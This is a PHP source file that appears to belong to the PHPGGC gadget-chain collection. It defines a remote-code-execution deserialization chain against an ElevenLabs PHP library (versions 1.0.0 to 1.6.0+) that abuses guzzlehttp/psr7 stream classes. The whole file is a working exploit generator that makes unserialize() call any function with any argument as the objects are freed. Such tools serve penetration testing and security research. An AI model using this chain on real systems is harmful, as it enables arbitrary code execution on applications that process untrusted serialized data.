<?php

namespace GadgetChain\ElevenLabs;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '1.0.0 <= 1.6.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs guzzlehttp/psr7 2.x, Guzzle itself is not needed. Fails with guzzlehttp/psr7 3.x. unserialize() throws a LogicException from FnStream::__wakeup() and the function is called once while the objects are freed.';

    public function generate(array $parameters)
    {
        $empty = new \GuzzleHttp\Psr7\BufferStream('');
        $sink = new \GuzzleHttp\Psr7\FnStream([
            'eof' => [$empty, 'eof'],
            'read' => [$empty, 'read'],
            'write' => $parameters['function'],
        ]);
        $source = new \GuzzleHttp\Psr7\BufferStream($parameters['parameter']);
        $cache = new \GuzzleHttp\Psr7\CachingStream($sink, $source);
        $stream = new \GuzzleHttp\Psr7\FnStream(['close' => [$cache, 'getContents']]);

        return new \ElevenLabs\Utils\File($stream);
    }
}
